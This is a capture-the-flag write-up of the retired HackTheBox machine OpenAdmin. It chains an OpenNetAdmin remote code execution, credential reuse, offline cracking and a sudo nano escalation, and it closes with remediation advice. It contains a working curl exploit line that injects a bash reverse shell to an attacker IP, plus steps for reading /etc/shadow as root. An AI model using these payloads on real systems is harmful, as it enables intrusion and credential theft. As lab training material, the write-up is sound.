# HackTheBox — OpenAdmin

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Target IP:** 10.10.10.171 *(HTB-assigned, changes per instance)*
**Skills:** Directory enumeration, OpenNetAdmin unauthenticated RCE (CVE-2018-16180), database credential reuse, SSH local port forwarding, source code review, password cracking, sudo misconfiguration (`nano`)

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

OpenAdmin is an easy-rated Linux machine that chains together several classic web and host misconfigurations. An outdated OpenNetAdmin install is vulnerable to unauthenticated remote code execution, which leaks database credentials that turn out to be reused as a valid system password. From there, an internal web application only reachable via SSH local port forwarding exposes a hardcoded password hash in its source code, cracking which reveals an SSH private key belonging to another user. That key's passphrase is cracked offline, giving full SSH access. Root is obtained through a sudo rule permitting `nano` on a specific file, which can be abused to read arbitrary files — including `/etc/shadow` — as root.

## Enumeration

### Nmap

```
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
```

### Directory Enumeration (Gobuster)

Gobuster revealed two directories of interest:

```
/music
/artwork
```

Browsing further within `/music/` led to `/music/ona/`, which hosted an installation of **OpenNetAdmin v18.1.1**.

## Initial Access

### CVE-2018-16180 — OpenNetAdmin Unauthenticated RCE

OpenNetAdmin 18.1.1 is affected by a known unauthenticated remote code execution vulnerability (CVE-2018-16180), exploitable through its `xajax` AJAX endpoint, which fails to sanitize user input before passing it to a shell command (via the `ping` tool functionality).

```bash
curl -s -d "xajax=window_submit&xajaxr=1574117726710&xajaxargs[]=tooltips&xajaxargs[]=ip%3D%3E;bash -c 'bash -i >%26 /dev/tcp/<attacker-ip>/4444 0>%261'&xajaxargs[]=ping" http://<target-ip>/ona/
```

With a listener running on port 4444, this returned a reverse shell on the target.

### Database Credential Discovery

Reviewing OpenNetAdmin's configuration files on disk revealed database connection credentials:

```php
'db_type' => 'mysqli',
'db_host' => 'localhost',
'db_login' => 'ona_sys',
'db_passwd' => '[REDACTED]',
'db_database' => 'ona_default',
'db_debug' => false
```

### Credential Reuse → SSH Access

The database password was reused as the SSH password for the user `jimmy`:

```bash
ssh jimmy@<target-ip>
```

This provided an initial authenticated shell. Checking group membership showed `jimmy` belonged to an `internal` group:

```
uid=1000(jimmy) gid=1000(jimmy) groups=1000(jimmy),1002(internal)
```

## Lateral Movement — From `jimmy` to `joanna`

### Discovering an Internal Web Application

Searching the filesystem for other `index.php` files revealed a second web application at `/var/www/internal/index.php`, not exposed externally. A process was also found listening only on `localhost`, so SSH local port forwarding was used to reach it from the attacker machine:

```bash
ssh jimmy@<target-ip> -L 52846:localhost:52846
```

### Source Code Review — Hardcoded Credential Hash

Reviewing the internal application's source revealed a hardcoded login check:

```php
if (isset($_POST['login']) && !empty($_POST['username']) && !empty($_POST['password'])) {
    if ($_POST['username'] == 'jimmy' && hash('sha512', $_POST['password']) == '[REDACTED SHA-512 HASH]') {
        $_SESSION['username'] = 'jimmy';
        header("Location: /main.php");
```

The SHA-512 hash was cracked offline to recover the plaintext login password for the internal application.

### Recovering an SSH Private Key

Logging into the internal application (reached via the forwarded port) with the cracked credentials exposed an RSA private SSH key, encrypted with a passphrase:

```
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,...
[REDACTED]
-----END RSA PRIVATE KEY-----
```

The key was converted with `ssh2john` and cracked offline using John the Ripper, recovering its passphrase. The key and passphrase authenticated as the user `joanna`:

```bash
ssh -i id_rsa joanna@<target-ip>
```

`user.txt` was retrieved from `joanna`'s home directory.

## Privilege Escalation

Running `sudo -l` as `joanna` showed a permitted command:

```
User joanna may run the following commands on openadmin:
    (ALL) NOPASSWD: /bin/nano /opt/priv
```

`nano` is not on GTFOBins' list of "intended" sudo-safe binaries — its built-in file browser (triggered via `Ctrl+R`, "Insert file") can be used to open and read **any** file on the filesystem, regardless of the file originally passed on the command line, because `nano` itself runs with root privileges.

### Exploitation

Using `sudo /bin/nano /opt/priv`, then `Ctrl+R` to open an arbitrary file, `/etc/shadow` was read directly, exposing the root password hash:

```
root:$6$...:18222:0:99999:7:::
```

This hash was cracked offline to recover root's plaintext password, allowing a full login as **root** (an alternative, non-cracking path is reading `/root/root.txt` directly through the same file-browser trick). `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2018-16180 (OpenNetAdmin RCE) | Outdated, unpatched OpenNetAdmin install reachable from the internet with no authentication | Patch/upgrade OpenNetAdmin or retire it; never expose internal network management tools to untrusted networks |
| Hardcoded DB credentials in config | Plaintext database password stored in an application config file | Store secrets in environment variables or a secrets manager, not in version-controlled or web-accessible files |
| Credential reuse | Database password reused as an OS-level SSH password | Enforce unique credentials per service/account |
| Hardcoded password hash in source | Application authentication logic hardcodes a credential hash directly in source | Use a proper authentication system backed by a database with salted, per-user hashes; never hardcode credentials in source code |
| Weak key passphrase | SSH private key protected by a crackable passphrase | Use strong, high-entropy passphrases for private keys, or enforce key-based auth without weak secondary secrets |
| Unsafe sudo rule on `nano` | `nano` is not sudo-safe — its file browser allows reading/writing arbitrary files as the privileged user | Never grant sudo access to general-purpose text editors; if a specific file must be edited with elevated rights, use a wrapper script with strict validation, or tools explicitly designed for privileged editing (e.g. `sudoedit` with proper restrictions) |

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory enumeration
- CVE-2018-16180 PoC (`curl`) — unauthenticated RCE against OpenNetAdmin
- `netcat` — reverse shell listener
- `ssh` — remote access, local port forwarding, and key-based login
- `ssh2john` + John the Ripper — offline hash/passphrase cracking
- `nano` — privilege escalation via sudo misconfiguration
